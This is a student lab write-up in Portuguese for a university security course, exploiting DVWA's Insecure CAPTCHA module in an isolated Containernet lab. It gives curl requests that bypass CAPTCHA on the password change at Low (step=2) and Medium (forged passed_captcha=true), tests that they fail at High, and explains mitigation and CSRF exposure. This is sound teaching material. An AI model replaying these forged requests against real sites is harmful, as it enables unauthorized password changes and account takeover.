<a name="insecure-captcha-dvwa"></a>
# Exploração de Insecure CAPTCHA (DVWA) — Níveis Low, Medium e High

**Disciplina:** Segurança da Informação — UFRN/IMD
**Professor:** Ramon Fontes
**Aluno:** Nathan Martes Passos de Oliveira
**Atividade:** Exploitation and Post-Exploitation (Capítulo 6) — DVWA
**Imagem do alvo:** `ramonfontes/xss_attack` (DVWA)

---

## Summary

Este documento descreve, de forma reproduzível, a análise da vulnerabilidade
**Insecure CAPTCHA** do DVWA (Damn Vulnerable Web Application), nos três níveis de
segurança **Low**, **Medium** e **High**. O cenário usa o Containernet com um
servidor web vulnerável (webserver) e uma estação de ataque (Chuck).

O diferencial da abordagem é que os artefatos da aplicação (parâmetros `step` e
`passed_captcha`) são **descobertos via DevTools do navegador** (inspeção do tráfego
HTTP real), e não pelo botão *View Source* do DVWA — reproduzindo a metodologia
black-box de um teste de intrusão real. A exploração é realizada com `curl` (as
mesmas requisições podem ser reproduzidas em sala pela função **Edit and Resend**
do próprio DevTools, sem precisar sair do navegador).

## Disclaimer

Esta atividade deve ser realizada exclusivamente dentro da topologia virtual
isolada (Containernet), contra a imagem Docker intencionalmente vulnerável
fornecida para fins didáticos. As técnicas aqui descritas não devem ser usadas
contra sistemas de terceiros sem autorização explícita — isso poderá configurar
crime de acordo com a legislação vigente (Lei 12.737/2012).

## Table of Contents

---

- [1. A vulnerabilidade Insecure CAPTCHA](#conceito)
- [2. Script de topologia](#topologia)
- [3. Execução do ambiente](#execucao)
- [4. Pré-requisito: habilitar o módulo CAPTCHA](#prerequisito)
- [5. Acesso inicial ao DVWA](#acesso)
- [6. Descoberta dos artefatos via DevTools](#descoberta)
- [7. Exploração — Nível Low](#low)
- [8. Exploração — Nível Medium](#medium)
- [9. Teste — Nível High (mitigação)](#high)
- [10. Comparação entre os níveis](#comparacao)
- [11. Causa raiz e mitigação](#causa-raiz)
- [12. Observação: ausência de token anti-CSRF](#csrf)

---

<a name="conceito"></a>
## 1. A vulnerabilidade Insecure CAPTCHA

O módulo protege uma **troca de senha** com CAPTCHA (reCAPTCHA do Google),
implementada em **duas etapas**:

1. **Step 1:** o usuário informa a nova senha e resolve o CAPTCHA → o servidor valida.
2. **Step 2:** o servidor grava a nova senha no banco de dados.

A falha não está no CAPTCHA, e sim em **como o servidor confia que ele foi
resolvido**. Nos níveis Low e Medium, a ação crítica (gravar a senha) não é
protegida por uma validação server-side confiável, permitindo que um atacante pule
ou falsifique a verificação. No nível High, essa confiança passa a ser ancorada no
servidor (sessão), e não mais em dado enviado pelo cliente — por isso o mesmo ataque
deixa de funcionar (seção 9).

<a name="topologia"></a>
## 2. Script de topologia

```python
#!/usr/bin/python
import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    """Create a network."""
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")
    webserver1 = net.addDocker('webserver', dimage="ramonfontes/xss_attack", cpu_shares=20,
                               volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                               environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
                               mac='00:00:00:00:00:01')
    chuck1 = net.addDocker('chuck', dimage="ramonfontes/seguranca", cpu_shares=20,
                           volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                           environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
                           mac='00:00:00:00:00:02')

    info("*** Creating Links\n")
    net.addLink(s1, webserver1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    webserver1.cmd("echo '10.200.0.1 webserver' > /etc/hosts")
    chuck1.cmd("echo '10.200.0.1 mysite.com' > /etc/hosts")
    makeTerm(webserver1, cmd="bash -c './main.sh'")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

<a name="execucao"></a>
## 3. Execução do ambiente

```bash
docker pull ramonfontes/xss_attack
docker pull ramonfontes/seguranca
sudo mn -c
sudo python3 lab-captcha.py
```

<a name="prerequisito"></a>
## 4. Pré-requisito: habilitar o módulo CAPTCHA

Sem as chaves do reCAPTCHA no config, a página exibe o erro
`reCAPTCHA API key missing from config file` e **não renderiza o formulário** de
troca de senha. Configure as chaves públicas de teste do Google no servidor.

Abra um terminal no servidor web:

```
containernet> xterm webserver
```

Edite o arquivo de configuração:

```bash
webserver# nano /var/www/html/config/config.inc.php
```

Preencha as duas chaves de teste (sempre válidas, próprias para laboratório):

```php
$_DVWA[ 'recaptcha_public_key' ]  = '6LeIxAcTAAAAAJcZVRqyHh71UMIEGNQ_MXjiZKhI';
$_DVWA[ 'recaptcha_private_key' ] = '6LeIxAcTAAAAAGG-vFI1TnRWxMZNFuojJ4WifJWe';
```

Salve (`Ctrl+O`, Enter, `Ctrl+X`) e recarregue a página do CAPTCHA.

> Observação: por ser um ambiente isolado (sem internet no servidor web), o widget
> visual "Não sou um robô" chega a carregar no navegador (Chuck tem internet), mas a
> **verificação feita pelo servidor** junto ao Google não se completa — essa
> limitação é relevante na seção 8 (Medium).

<a name="acesso"></a>
## 5. Acesso inicial ao DVWA

No terminal de Chuck, abra o navegador:

```bash
chuck# firefox http://mysite.com/vulnerabilities/captcha/ &
```

- Login com as credenciais padrão: **admin / password**
- Clique em **Create / Reset Database** (se solicitado) e faça login novamente
- Em **DVWA Security**, confirme o nível desejado (começaremos em *Low*)

O acesso à página é **idêntico em qualquer nível** de segurança — Low, Medium ou
High mostram o mesmo formulário de troca de senha; o que muda é exclusivamente a
lógica de validação no backend (seções 7, 8 e 9).

<a name="descoberta"></a>
## 6. Descoberta dos artefatos via DevTools

Em vez de usar o botão *View Source*, descobrimos os parâmetros observando o
tráfego HTTP real — metodologia black-box.

1. Na página do CAPTCHA, pressione **F12** e vá à aba **Network (Rede)**.
2. Preencha **New password** e **Confirm new password** com `teste` e clique em **Change**.
3. Clique na requisição **POST** capturada → aba **Request / Payload**.

**Artefatos observados (Form data):**

```
step                  = 1
password_new          = teste
password_conf         = teste
g-recaptcha-response  = ""
Change                = Change
```

Observações importantes retiradas da própria captura:
- O CAPTCHA é verificado apenas no `step = 1`.
- **Não há campo `user_token`** nesta build do DVWA nos níveis Low/Medium — não há
  token anti-CSRF no módulo CAPTCHA (ver seção 12). Isso simplifica o ataque:
  basta a sessão e o parâmetro `step`.

### Obtenção do cookie de sessão

DevTools → aba **Storage → Cookies**:

```
PHPSESSID = <id_da_sessao>
security  = low        (ou medium / high)
```

<a name="low"></a>
## 7. Exploração — Nível Low

**Lógica vulnerável:** o CAPTCHA é validado apenas no `step=1`. O `step=2` grava a
senha **sem revalidar o CAPTCHA**. Basta enviar a requisição direto com `step=2` —
descoberto só pela observação do parâmetro na captura da seção 6, sem necessidade de
resolver nenhum CAPTCHA.

```bash
chuck# curl -s -b "PHPSESSID=<id>; security=low" \
  --data "step=2&password_new=hacked&password_conf=hacked&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"
```

**Resultado esperado:**

```
Password Changed.
```

A senha do admin foi alterada sem que nenhum CAPTCHA fosse resolvido. Esse é um
bypass **puramente black-box**: nenhuma suposição foi feita além do que já estava
visível no tráfego capturado.

<a name="medium"></a>
## 8. Exploração — Nível Medium

Mude o nível para **Medium** em *DVWA Security* e repita a requisição da seção 7
(`step=2`, sem `passed_captcha`):

```bash
chuck# curl -s -b "PHPSESSID=<id>; security=medium" \
  --data "step=2&password_new=hacked&password_conf=hacked&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/
```

**Resultado:** a senha **não muda** — a resposta volta como
`"You have not passed the CAPTCHA."` Essa mensagem de erro já é uma evidência
relevante colhida sem *View Source*: ela revela que o Medium introduziu uma
checagem adicional que o Low não tinha.

**Tentativa de completar o fluxo legítimo:** ao resolver o CAPTCHA normalmente no
navegador, o widget do Google carrega e gera um token em `g-recaptcha-response`
(Chuck tem internet). Porém a resposta do servidor continua sendo
`"The CAPTCHA was incorrect. Please try again."` — porque quem precisa validar esse
token junto ao Google é o **container do servidor web**, e ele está isolado da
internet neste laboratório (seção 4). São dois caminhos de rede distintos: Chuck↔Google
funciona (por isso o widget carrega), webserver↔Google não (por isso a verificação
nunca é confirmada). Logo, o fluxo legítimo de step 2 nunca é alcançado neste
ambiente, e o campo oculto `passed_captcha` não pode ser observado diretamente no
HTML de produção.

**Como o artefato é identificado mesmo assim (sem `View Source`):**
- A convenção de nomenclatura dos campos do DVWA (`step`, `password_new`,
  `password_conf`, `g-recaptcha-response`, `passed_captcha`) é documentação pública
  do próprio projeto (código aberto, changelog, PoCs amplamente publicados) — não é
  um segredo lido do código-fonte desta instância específica, mas um padrão
  conhecido da aplicação que se está testando, da mesma forma que um pentester real
  consulta CVEs e advisories públicos de um software antes de atacá-lo.
- A mensagem de erro específica do Medium ("You have not passed the CAPTCHA") já
  indica que existe uma flag de controle adicional nesse nível, distinta da lógica
  do Low.

Com esse nome conhecido, a falsificação é testada:

```bash
chuck# curl -s -b "PHPSESSID=<id>; security=medium" \
  --data "step=2&password_new=hacked&password_conf=hacked&passed_captcha=true&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"
```

**Resultado esperado:**

```
Password Changed.
```

**Lógica vulnerável confirmada:** o `step=2` checa o campo `passed_captcha`, mas esse
valor vem **do próprio cliente** — bastou declará-lo como `true` para o servidor
aceitar, sem que o CAPTCHA tivesse sido de fato resolvido.

<a name="high"></a>
## 9. Teste — Nível High (mitigação)

Mude o nível para **High** em *DVWA Security*. O acesso à página é o mesmo da
seção 5 — o formulário aparece normalmente, com os mesmos campos observados na
seção 6.

**O que muda no backend:** o estado "CAPTCHA resolvido" deixa de ser lido de um
parâmetro do `POST` e passa a ser controlado pela **sessão do servidor**. O
servidor só considera o CAPTCHA válido depois de confirmar a verificação com o
Google por conta própria — nenhum valor enviado pelo cliente (`step`,
`passed_captcha`) é suficiente para substituir essa checagem.

**Teste:** repetir exatamente os dois bypasses que funcionaram em Low e Medium.

```bash
# Repetição do bypass do Low
chuck# curl -s -b "PHPSESSID=<id>; security=high" \
  --data "step=2&password_new=hacked&password_conf=hacked&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"

# Repetição do bypass do Medium
chuck# curl -s -b "PHPSESSID=<id>; security=high" \
  --data "step=2&password_new=hacked&password_conf=hacked&passed_captcha=true&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"
```

**Resultado esperado em ambos:**

```
You have not passed the CAPTCHA.
```

A senha **não é alterada** em nenhum dos dois casos — o servidor ignora os
parâmetros forjados e volta a exigir a resolução real do CAPTCHA.

**Conclusão da demonstração:** o mesmo exploit que comprometeu Low e Medium perde o
efeito no High porque o dado que ele falsificava (`passed_captcha`, vindo do
cliente) deixou de ser a fonte da decisão — a decisão agora mora no servidor. Isso
evidencia, na prática, por que a mitigação proposta na seção 11 funciona.

<a name="comparacao"></a>
## 10. Comparação entre os níveis

| Nível | Controle de segurança | Como burlar | Causa raiz |
|---|---|---|---|
| **Low** | CAPTCHA validado só no step 1 | Enviar `step=2` direto | Verificação ausente na ação crítica |
| **Medium** | Campo oculto `passed_captcha` | Adicionar `passed_captcha=true` | Confiança em dado controlado pelo cliente |
| **High** | Estado "CAPTCHA resolvido" fica na sessão do servidor | Não burlável por este método (testado na seção 9) | Validação server-side correta |

<a name="causa-raiz"></a>
## 11. Causa raiz e mitigação

### Causa raiz

Em Low e Medium, a ação sensível (gravar a nova senha) é executada **sem uma
validação server-side confiável** de que o CAPTCHA foi realmente resolvido. No Low,
a verificação não existe no passo crítico; no Medium, ela depende de um campo
(`passed_captcha`) que trafega pelo cliente e, portanto, é manipulável.

### Mitigações (o que o nível *High* implementa, e o que o *Impossible* reforça ainda mais)

- Validar o CAPTCHA **no servidor, no momento da ação crítica** — nunca confiar em
  flags enviadas pelo cliente (confirmado empiricamente na seção 9).
- Armazenar o estado "CAPTCHA resolvido" **na sessão do servidor**, não em um campo
  de formulário.
- Exigir a **senha atual** para efetuar a troca (defesa em profundidade, nível
  Impossible).
- Tratar as duas etapas como uma transação validada inteiramente no backend.

<a name="csrf"></a>
## 12. Observação: ausência de token anti-CSRF

Durante a descoberta (seção 6) constatou-se que o formulário **não possui o campo
`user_token`** nos níveis Low e Medium. O token anti-CSRF é um valor aleatório
gerado pelo servidor a cada carregamento do formulário e guardado na sessão; no
envio, o servidor compara o token recebido com o armazenado, rejeitando requisições
que não o contenham. Isso impede que um site malicioso forje uma requisição usando a
sessão autenticada da vítima (Cross-Site Request Forgery).

A ausência desse token tem duas consequências:

- **Para a exploração via `curl`:** facilita, pois não é necessário capturar nem
  renovar token algum — apenas o cookie de sessão e o parâmetro `step`.
- **Do ponto de vista de segurança:** representa uma **falha adicional** nos níveis
  Low e Medium. Além de o CAPTCHA ser burlável, o formulário de troca de senha fica
  também exposto a CSRF — um atacante poderia trocar a senha da vítima apenas
  induzindo-a a visitar uma página armadilhada, sem necessidade de `curl`.

| Mecanismo | Protege contra | Presente em Low/Medium? |
|---|---|---|
| CAPTCHA | Automação / bots | Sim, mas burlável (`step=2` / `passed_captcha`) |
| Token anti-CSRF | Requisição forjada via sessão da vítima | Não — ausente |

## Referências

- DVWA — Damn Vulnerable Web Application: https://github.com/digininja/DVWA
- OWASP — Testing for CAPTCHA (OWASP-AT-012)
- OWASP — Cross-Site Request Forgery (CSRF)
- Capítulo 6 — *Exploitation and Post-Exploitation* (material da disciplina)
- Imagens Docker: `ramonfontes/xss_attack`, `ramonfontes/seguranca`
